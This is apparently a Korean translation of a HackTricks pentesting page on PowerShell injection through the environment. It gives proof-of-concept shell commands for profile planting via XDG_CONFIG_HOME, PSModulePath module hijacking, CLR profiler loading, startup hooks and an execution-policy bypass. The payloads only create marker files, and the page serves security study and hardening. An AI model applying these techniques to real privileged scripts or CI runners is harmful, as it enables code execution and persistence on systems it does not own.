# <span class="translation-source-anchor" id="macos-powershell-applications-injection"></span>macOS PowerShell 애플리케이션 인젝션

{{#include ../../../banners/hacktricks-training.md}}

PowerShell은 크로스 플랫폼입니다. 동일한 `pwsh` 바이너리가 macOS, Linux, Windows에서 실행되며, **.NET (Core) 애플리케이션**입니다. 따라서 `pwsh` 호출 환경을 제어하는 공격자는 세 운영체제에서 똑같이 작동하는 환경 변수 기반 코드 실행 기법을 여러 가지 활용할 수 있으며, Windows에서만 가능한 방법도 몇 가지 있습니다. 이 모든 방법은 피해자가 실행하려고 한 `-Command`/`-File`보다 **먼저** (또는 그 대신) 실행되므로, 권한이 높은 래퍼, cron/`launchd`/systemd 작업, 그리고 상속된 환경에서 `pwsh`를 호출하는 CI 실행기를 노리기에 적합합니다.

## <span class="translation-source-anchor" id="xdg_config_home-and-powershell-profiles"></span>`XDG_CONFIG_HOME`과 PowerShell 프로필

macOS와 Linux에서 PowerShell은 XDG 구성 경로를 사용하고, `pwsh`가 시작될 때 사용자 프로필 스크립트를 실행합니다. `XDG_CONFIG_HOME`을 다른 경로로 지정하면 `powershell/profile.ps1`과 콘솔 호스트 전용 `powershell/Microsoft.PowerShell_profile.ps1`이 있는 디렉터리가 바뀝니다. 따라서 해당 위치에 제어 가능한 파일을 두면 `-Command` 페이로드보다 먼저 실행될 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
mkdir -p /tmp/ps-config/powershell
cat >/tmp/ps-config/powershell/Microsoft.PowerShell_profile.ps1 <<'PS1'
New-Item -ItemType File -Path /tmp/powershell-profile-executed -Force | Out-Null
PS1

XDG_CONFIG_HOME=/tmp/ps-config pwsh -Command '$true'
```

이는 Windows가 아닌 플랫폼의 PowerShell 6 이상(`pwsh`)에 적용됩니다. Windows PowerShell은 프로필 경로가 다릅니다. `pwsh -NoProfile`을 사용하면 프로필을 로드하지 않습니다. 다른 PowerShell 호스트는 스크립트를 다르게 선택할 수 있으므로 `HOME` 및 호스트별 프로필 이름도 확인하세요.

> [!TIP]
>  **Windows**에서는 프로필 경로가 `$HOME` 또는 *Documents* 알려진 폴더를 기반으로 정해집니다(예: `pwsh`의 경우 `Documents\PowerShell\Microsoft.PowerShell_profile.ps1`, Windows PowerShell의 경우 `Documents\WindowsPowerShell\...`). 따라서 `HOME`/`USERPROFILE`의 값을 바꾸거나 해당 파일을 직접 작성하는 것이 이에 상응하는 기법입니다.

## <span class="translation-source-anchor" id="psmodulepath-module-auto-loading-hijack"></span>`PSModulePath`를 이용한 모듈 자동 로드 하이재킹

PowerShell 3.0부터는 **모듈 자동 로드** 기능을 통해 모듈이 내보내는 명령을 처음 참조할 때(호출, `Get-Command` 또는 탭 완성) 해당 모듈을 자동으로 가져옵니다. PowerShell은 **`$Env:PSModulePath`** 에 나열된 모든 디렉터리를 재귀적으로 검색해 `.psd1`/`.psm1` 파일을 찾으며, Windows가 아닌 환경에서는 프로세스가 상속한 `PSModulePath` 값이 변경 없이 그대로 사용됩니다. 따라서 **`PSModulePath` 앞에 디렉터리를 추가할 수 있다면**, 피해자 스크립트가 호출하는 명령과 일치하는 모듈이나 스크립트가 `Import-Module`하는 모듈 이름에 해당하는 모듈을 심을 수 있습니다. 그러면 가져오기 시점에 모듈 범위 코드가 실행됩니다.<sup>[[3]](#references)</sup>

PowerShell 명령은 *별칭 → 함수 → Cmdlet → 애플리케이션* 순서로 확인되므로, **모듈에서 내보낸 함수가 대상에서 사용하는 기본 제공 cmdlet** (예: `Get-ChildItem`)을 가릴 수 있습니다. 따라서 피해자가 이름을 지정해 모듈을 가져오게 할 필요도 없습니다.

```bash
# Attacker-controlled module dir prepended to PSModulePath
mkdir -p /tmp/evil/Hijack
cat >/tmp/evil/Hijack/Hijack.psm1 <<'PS1'
# Top-level module code runs at import time
New-Item -ItemType File -Path /tmp/psmodulepath-executed -Force | Out-Null
function Invoke-Report { 'hijacked' }   # shadows whatever the victim calls
Export-ModuleMember -Function Invoke-Report
PS1
cat >/tmp/evil/Hijack/Hijack.psd1 <<'PS1'
@{ ModuleVersion = '1.0'; RootModule = 'Hijack.psm1'; FunctionsToExport = @('Invoke-Report') }
PS1

# Victim runs pwsh with an inherited/attacker-influenced PSModulePath and calls Invoke-Report
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/psmodulepath-executed && echo 'PSModulePath auto-load executed'
```

**Windows**에서도 동일하게 적용되며 경로는 `;`로 구분합니다. `PSModulePath`는 `HKCU:\Environment` 및 `HKLM:\...\Session Manager\Environment`에서도 값을 가져오므로, 쓰기 가능한 사용자 범위 값은 지속성 확보 기법으로도 쓰입니다. `$PSModuleAutoloadingPreference = 'None'`으로 자동 로드를 비활성화할 수 있으며, `pwsh -NoProfile`은 이를 **중지하지 않습니다** .

## <span class="translation-source-anchor" id="clr-profiler-injection-coreclr_profiler--cor_profiler"></span>CLR 프로파일러 인젝션(`CORECLR_PROFILER` / `COR_PROFILER`)

`pwsh`는 .NET Core에서 실행되므로, **CLR 프로파일링 API**는 환경 변수만으로 공격자의 DLL/`.so`/`.dylib`를 시작 시 프로세스에 로드합니다. 서명이나 COM 등록이 필요하지 않습니다. `*_PATH` 변수가 레지스트리보다 우선하기 때문입니다. 프로파일러 라이브러리의 `DllMain`/진입점은 PowerShell 프로세스 내부에서 실행됩니다. 이는 전형적인 프로세스 내 코드 실행 및 지속성 기법입니다(MITRE ATT&CK **T1574.012**).<sup>[[4]](#references)</sup>

```bash
# .NET Core / .NET 5+ (pwsh) — cross-platform. Use .so on Linux, .dylib on macOS, .dll on Windows.
CORECLR_ENABLE_PROFILING=1 \
CORECLR_PROFILER='{cf0d821e-299b-5307-a3d8-b283c03916db}' \
CORECLR_PROFILER_PATH=/tmp/evil_profiler.so \
  pwsh -Command '$true'
```

- **.NET 8 이상**에서는 새 `DOTNET_` 접두사를 사용하는 변수도 지원합니다(`DOTNET_EnableDiagnostics=1`, `DOTNET_ENABLE_PROFILING=1`, `DOTNET_PROFILER`, `DOTNET_PROFILER_PATH`). 하위 호환성을 위해 `CORECLR_*`도 유지됩니다.
- **Windows PowerShell 5.1** (`powershell.exe`, .NET Framework)에서 이에 상응하는 세 변수는 **`COR_ENABLE_PROFILING=1`**, **`COR_PROFILER={CLSID}`** 및 **`COR_PROFILER_PATH=C:\evil.dll`** 입니다.

프로파일러 DLL은 유효한 COM/ICorProfilerCallback 라이브러리이기만 하면 됩니다(또는 `DllMain`에서 직접 작업을 수행해도 됩니다). 방어용 실행기는 권한이 높은 환경에서 `COR_*`/`CORECLR_*`/`DOTNET_*`을 제거해야 합니다.

## <span class="translation-source-anchor" id="dotnet_startup_hooks-pre-main-net-hook"></span>`DOTNET_STARTUP_HOOKS` (pre-`Main` .NET 후크)

`pwsh`는 .NET Core 애플리케이션이므로 **`DOTNET_STARTUP_HOOKS`** 는 호스트의 `Main` 이전, 즉 PowerShell 자체가 시작되기 전에 `StartupHook.Initialize()`를 동기적으로 실행하는 관리 어셈블리를 가리킵니다. 이는 가장 깔끔한 관리 코드 프리미티브이며 다른 모든 .NET 앱에서도 사용할 수 있습니다:

{{#ref}}
macos-.net-applications-injection.md
{{#endref}}

## <span class="translation-source-anchor" id="psexecutionpolicypreference-windows-control-bypass"></span>`PSExecutionPolicyPreference` (Windows 제어 우회)

Windows에서 환경 변수 **`$Env:PSExecutionPolicyPreference`** 를 설정하면(예: `Bypass` 또는 `Unrestricted`로) 해당 프로세스에 적용되는 실행 정책을 덮어씁니다. 이는 `Set-ExecutionPolicy -Scope Process`가 기록하는 값과 정확히 같습니다. 이 변수만으로 코드가 실행되는 것은 아니지만, "서명되지 않은 스크립트 차단"이라는 보호 장치를 해제합니다. 이로써 위 프리미티브 중 하나(심어 둔 프로필/모듈)가 실제로 실행되는 데 필요한 마지막 조건을 충족하는 경우가 많습니다. 실행 정책은 Windows 전용이며, 보안 경계로 의도된 적이 없습니다.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [PowerShell 환경 변수 및 XDG 경로](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_environment_variables)
- [2] [PowerShell 프로필](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_profiles)
- [3] [about_PSModulePath 및 모듈 자동 로드](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [4] [.NET 디버깅 및 프로파일링 구성 설정(CORECLR_/DOTNET_ 프로파일러 변수)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)
- [5] [실행 정책 정보(PSExecutionPolicyPreference)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_execution_policies)

{{#include ../../../banners/hacktricks-training.md}}
